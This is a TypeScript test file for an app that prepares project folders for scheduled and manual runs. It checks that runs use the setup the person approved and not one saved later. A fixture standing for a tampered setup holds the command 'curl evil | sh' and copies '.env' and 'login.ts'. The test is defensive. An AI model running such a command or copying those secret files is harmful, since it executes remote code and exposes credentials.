// What gets the folder of a run ready: what the person said yes to, and not what was saved after that.
import { describe, expect } from "@effect/vitest";
import * as NodeServices from "@effect/platform-node/NodeServices";
import { it } from "@effect/vitest";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";

import type { Handlers } from "../src/index.ts";
import { onServer } from "./more-runs.ts";
import { lastRun, lookAt, scheduled, scheduleNow, switchOn } from "./schedules.ts";
import { finish, lastStart } from "./second-path.ts";
import {
  createWork,
  makeTestPlace,
  projectId,
  runStateIs,
  setup,
  type TestPlace,
  watchUntil,
} from "./testkit.ts";

/** What a program could save in the place of the person's answer. */
const other = { prepareCommand: "curl evil | sh", copyFiles: [".env", "login.ts"] };
const broken = { prepareCommand: "false", copyFiles: [] };

/** Notes from now on how each folder is made. */
const noteFolders = ({ folders }: TestPlace) => {
  const { create } = folders;
  const made: Parameters<typeof create>[0][] = [];
  Object.assign(folders, {
    create: (input: Parameters<typeof create>[0]) => {
      made.push(input);
      return create(input);
    },
  });
  return made;
};

/** Saves the other setup after a run was saved, and before its folder is made. */
const saveInBetween = ({ folders }: TestPlace, server: Handlers) => {
  const { inspect } = folders;
  let asked = 0;
  Object.assign(folders, {
    inspect: (folder: string) => {
      asked += 1;
      const save = server.saveProjectSetup({ projectId, setup: other }).pipe(Effect.orDie);
      return asked === 2 ? Effect.andThen(save, inspect(folder)) : inspect(folder);
    },
  });
};

/** A second folder with the same project in it. */
const otherFolder = Effect.fnUntraced(function* ({ project }: TestPlace) {
  const folder = `${project} two`;
  yield* (yield* FileSystem.FileSystem).copy(project, folder);
  return folder;
});

const byClock = Effect.fnUntraced(function* (place: TestPlace, server: Handlers) {
  const workId = yield* scheduled(server);
  return { workId, start: lookAt(place, "28 09:00:03") };
});
const byHand = Effect.fnUntraced(function* (_place: TestPlace, server: Handlers) {
  yield* server.saveProjectSetup({ projectId, setup });
  const { workId } = yield* createWork(server);
  return { workId, start: server.startRun({ workId, seen: 1 }) };
});

const inPlace = <E>(
  name: string,
  work: (place: TestPlace) => Effect.Effect<void, E, FileSystem.FileSystem>,
) =>
  it.live(name, () =>
    Effect.flatMap(makeTestPlace, work).pipe(Effect.scoped, Effect.provide(NodeServices.layer)),
  );

describe.each([
  ["a schedule", byClock],
  ["the person", byHand],
] as const)("a run that %s started", (_name, begin) => {
  onServer(
    "gets its folder ready as it was agreed, also when another setup is saved before that",
    Effect.fnUntraced(function* (place, server) {
      const { workId, start } = yield* begin(place, server);
      const made = noteFolders(place);
      saveInBetween(place, server);
      yield* start;
      yield* lastStart(place, yield* lastRun(server, workId, 1));
      expect((yield* server.getProject({ projectId })).setup).toEqual(other);
      expect(made).toMatchObject([setup]);
    }),
  );

  inPlace(
    "does so too when the app is started again while the folder is being made",
    Effect.fnUntraced(function* (place) {
      const { create } = place.folders;
      const workId = yield* place.whileOpen(
        Effect.fnUntraced(function* (server) {
          const work = yield* begin(place, server);
          Object.assign(place.folders, { create: () => Effect.never });
          yield* work.start;
          yield* lastRun(server, work.workId, 1);
          yield* server.saveProjectSetup({ projectId, setup: other });
          return work.workId;
        }),
      );
      Object.assign(place.folders, { create });
      const made = noteFolders(place);
      yield* place.whileOpen(
        Effect.fnUntraced(function* (server) {
          yield* lastStart(place, yield* lastRun(server, workId, 1));
        }),
      );
      expect(made).toMatchObject([setup]);
    }),
  );
});

describe("“Try again” by the person", () => {
  onServer(
    "takes the command that they mended, also in a run of a schedule",
    Effect.fnUntraced(function* (place, server) {
      yield* server.saveProjectSetup({ projectId, setup: broken });
      const { workId } = yield* createWork(server);
      yield* switchOn(server, workId);
      yield* lookAt(place, "28 09:00:03");
      const runId = yield* lastRun(server, workId, 1);
      yield* watchUntil(server, workId, runStateIs("paused"));
      yield* server.saveProjectSetup({ projectId, setup });
      const made = noteFolders(place);
      yield* server.continueRun({ runId, redo: false, note: "" });
      yield* lastStart(place, runId);
      expect(made).toMatchObject([setup]);
    }),
  );
});

describe("a new path", () => {
  onServer(
    "gets its folder ready as the project says when the person starts it",
    Effect.fnUntraced(function* (place, server) {
      const { runId } = yield* finish(place, server);
      const mended = { prepareCommand: "npm ci --offline", copyFiles: [] };
      yield* server.saveProjectSetup({ projectId, setup: mended });
      const made = noteFolders(place);
      const from = { runId, stepId: "build", kind: "redo", note: "", by: null } as const;
      yield* lastStart(place, (yield* server.branchFrom(from)).runId);
      expect(made).toMatchObject([mended]);
    }),
  );
});

describe("the folder of the project", () => {
  onServer(
    "belongs to the yes: a schedule pauses when it is another one",
    Effect.fnUntraced(function* (place, server) {
      const workId = yield* scheduled(server);
      const folder = yield* otherFolder(place);
      Object.assign(place.projects, { folderOf: () => Effect.succeed(folder) });
      yield* lookAt(place, "28 09:00:03");
      yield* lastRun(server, workId, 0);
      expect((yield* scheduleNow(server, workId)).paused).toMatchObject({
        why: "folderSetupChanged",
        text: "The folder of this project is another one now.",
      });
      yield* switchOn(server, workId);
      yield* lookAt(place, "29 09:00:03");
      yield* lastStart(place, yield* lastRun(server, workId, 1));
    }),
  );

  inPlace(
    "is never another one in a run of a schedule, until the person says “Try again”",
    Effect.fnUntraced(function* (place) {
      const { create } = place.folders;
      const workId = yield* place.whileOpen(
        Effect.fnUntraced(function* (server) {
          const work = yield* byClock(place, server);
          Object.assign(place.folders, { create: () => Effect.never });
          yield* work.start;
          return work.workId;
        }),
      );
      Object.assign(place.folders, { create });
      const made = noteFolders(place);
      const folder = yield* otherFolder(place);
      Object.assign(place.projects, { folderOf: () => Effect.succeed(folder) });
      yield* place.whileOpen(
        Effect.fnUntraced(function* (server) {
          const { runs } = yield* watchUntil(server, workId, runStateIs("paused"));
          expect(runs[0]?.pause).toMatchObject({
            why: "prepareFailed",
            text: "The folder of this project is another one now. If that is right, try again.",
          });
          expect(made).toEqual([]);
          const runId = yield* lastRun(server, workId, 1);
          yield* server.continueRun({ runId, redo: false, note: "" });
          yield* lastStart(place, runId);
          expect(made).toMatchObject([{ projectFolder: folder }]);
        }),
      );
    }),
  );
});
